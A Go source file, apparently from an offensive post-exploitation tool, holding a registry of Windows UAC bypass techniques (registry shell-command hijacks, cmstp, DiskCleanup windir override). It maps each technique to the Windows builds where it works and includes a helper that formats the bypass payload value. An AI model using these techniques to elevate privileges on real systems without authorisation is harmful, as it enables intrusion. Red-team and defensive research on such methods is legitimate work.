package main

// uac_methods.go is the Windows uac_bypass method registry: one row per
// technique with the Windows build range in which it is documented to work.
// The build numbers and method numbers come from UACME's method table
// (hfiref0x/UACME README "Methods List" and Source/Shared/ntos/ntbuilds.h),
// plus the MSITPros cmstp research referenced there. The registry itself is
// platform-neutral so the availability rules can be unit-tested on every CI
// runner; only uac_bypass_windows.go executes the methods.

import (
	"fmt"
	"sort"
	"strings"
)

// Windows build numbers used by uacMethodAvailability (ntbuilds.h names in
// the comments).
const (
	uacWin7RTM   = 7600  // NT_WIN7_RTM
	uacWin81Blue = 9600  // NT_WIN8_BLUE
	uacWin10TH1  = 10240 // NT_WIN10_THRESHOLD1
	uacWin10RS2  = 15031 // fixed: EventVwr.exe redesigned
	uacWin10RS3  = 16215 // fixed: App Paths shell update
	uacWin10RS4  = 17134 // NT_WIN10_REDSTONE4
	uacWin1021H2 = 19044 // NT_WIN10_21H2 (DiskCleanup quote handling changes)
	uacWin1121H2 = 22000 // NT_WIN11_21H2
)

// uacMethodSpec describes one uac_bypass method.
//
// MinBuild is the first Windows build where the technique is documented to
// work; a zero value disables the lower-bound check. FixedBuild is the build
// where the technique is documented to have stopped working; zero means no
// fix is documented. Implemented=false rows are kept so the operator gets a
// precise reason instead of a generic "unknown method".
type uacMethodSpec struct {
	Name        string
	MinBuild    uint32
	FixedBuild  uint32
	Implemented bool
	Note        string
}

// uacMethodRegistry is the single source of truth for the Windows methods in
// the uac_bypass switch. Order follows the UACME method numbering.
var uacMethodRegistry = []uacMethodSpec{
	{
		Name: "eventvwr", MinBuild: uacWin7RTM, FixedBuild: uacWin10RS2, Implemented: true,
		Note: "mscfile shell open command hijack + eventvwr.exe; UACME #25 (fixed in Windows 10 RS2 build 15031)",
	},
	{
		Name: "fodhelper", MinBuild: uacWin10TH1, Implemented: true,
		Note: "ms-settings shell open command hijack + fodhelper.exe; UACME #33",
	},
	{
		Name: "computerdefaults", MinBuild: uacWin10RS4, Implemented: true,
		Note: "ms-settings shell open command hijack + computerdefaults.exe; UACME #62",
	},
	{
		Name: "sdclt", MinBuild: uacWin10TH1, FixedBuild: uacWin10RS3, Implemented: true,
		Note: "App Paths control.exe hijack + sdclt.exe /KickOffElevation; UACME #29 (fixed in Windows 10 RS3 build 16215)",
	},
	{
		Name: "cmstp", MinBuild: uacWin7RTM, Implemented: true,
		Note: "AutoElevated cmstp.exe INF /au; MSITPros research (no fixed build recorded in UACME)",
	},
	{
		Name: "cmstplua", MinBuild: uacWin7RTM, Implemented: true,
		Note: "elevated COM ICMLuaUtil::ShellExec; UACME #41",
	},
	{
		Name: "wsreset", MinBuild: uacWin10RS4, FixedBuild: uacWin1121H2, Implemented: true,
		Note: "AppX package shell open command hijack + WSReset.exe; UACME #56 (removed in UACME v3.7.0; fixed in Windows 11 build 22000)",
	},
	{
		Name: "disk_cleanup", MinBuild: uacWin81Blue, Implemented: true,
		Note: "HKCU\\Environment\\windir override + DiskCleanup SilentCleanup scheduled task; UACME #34",
	},
	{
		Name: "wusa", MinBuild: uacWin7RTM, FixedBuild: 10147, Implemented: false,
		Note: "retired UACME DLL-hijack / junction race methods (#6/#7/#9/#10/#36/#37): they need an operator-supplied proxy DLL plus a cab/extract race; WUSA /extract was removed in Windows 10 TH1 (build 10147) and the junction race was fixed on Windows 11 24H2",
	},
}

// lookupUACMethod resolves a method name case-insensitively (operators and
// older clients may send mixed case; the Windows build numbers never do).
func lookupUACMethod(name string) (uacMethodSpec, bool) {
	n := strings.ToLower(strings.TrimSpace(name))
	for _, spec := range uacMethodRegistry {
		if spec.Name == n {
			return spec, true
		}
	}
	return uacMethodSpec{}, false
}

// uacMethodAvailability reports whether a method is both implemented and
// inside its documented Windows build range. A zero build (RtlGetVersion
// unavailable) skips the version gate instead of refusing blindly.
func uacMethodAvailability(spec uacMethodSpec, build uint32) (bool, string) {
	if !spec.Implemented {
		return false, spec.Note
	}
	if build == 0 {
		return true, ""
	}
	if spec.MinBuild > 0 && build < spec.MinBuild {
		return false, fmt.Sprintf("requires Windows build %d or newer (this build is %d)", spec.MinBuild, build)
	}
	if spec.FixedBuild > 0 && build >= spec.FixedBuild {
		return false, fmt.Sprintf("documented as fixed in Windows build %d (this build is %d)", spec.FixedBuild, build)
	}
	return true, ""
}

// uacAvailableMethodNames returns the sorted names an operator can use on a
// given Windows build.
func uacAvailableMethodNames(build uint32) []string {
	out := make([]string, 0, len(uacMethodRegistry))
	for _, spec := range uacMethodRegistry {
		if ok, _ := uacMethodAvailability(spec, build); ok {
			out = append(out, spec.Name)
		}
	}
	sort.Strings(out)
	return out
}

// uacMethodPlan is the pre-flight for uacBypass on Windows: it resolves the
// method, refuses unimplemented rows with their specific reason, and refuses
// rows outside their documented build range instead of launching a trigger
// that cannot work on the current Windows build.
func uacMethodPlan(name string, build uint32) (uacMethodSpec, error) {
	normalized := strings.ToLower(strings.TrimSpace(name))
	spec, ok := lookupUACMethod(normalized)
	if !ok {
		return uacMethodSpec{}, fmt.Errorf("uac_bypass: unknown method %q on Windows (available on this build: %s)",
			normalized, strings.Join(uacAvailableMethodNames(build), ", "))
	}
	if !spec.Implemented {
		return uacMethodSpec{}, fmt.Errorf("uac_bypass: method %q is not implemented: %s", spec.Name, spec.Note)
	}
	if available, reason := uacMethodAvailability(spec, build); !available {
		return uacMethodSpec{}, fmt.Errorf("uac_bypass: method %q is not available on this Windows build: %s", spec.Name, reason)
	}
	return spec, nil
}

// uacDiskCleanupEnvValue builds the HKCU\Environment\windir value for the
// disk_cleanup method. UACME #34 wraps the payload in quotes so the elevated
// task launches the chosen executable; from Windows 10 21H2 (build 19044) on,
// the leading quote is dropped because Task Scheduler strips it (UACME's
// "quoteFix" branch).
func uacDiskCleanupEnvValue(payload string, build uint32) string {
	if build >= uacWin1021H2 {
		return payload + `"`
	}
	return `"` + payload + `"`
}

// uacPayloadSafe rejects payloads that cannot be a registry command or file
// path: NUL/CR/LF break the REG_SZ and the command line built for wsreset.
func uacPayloadSafe(payload string) error {
	if len(payload) > 1024 {
		return fmt.Errorf("payload too long (max 1024 bytes)")
	}
	if strings.ContainsAny(payload, "\x00\r\n") {
		return fmt.Errorf("payload contains control characters")
	}
	return nil
}
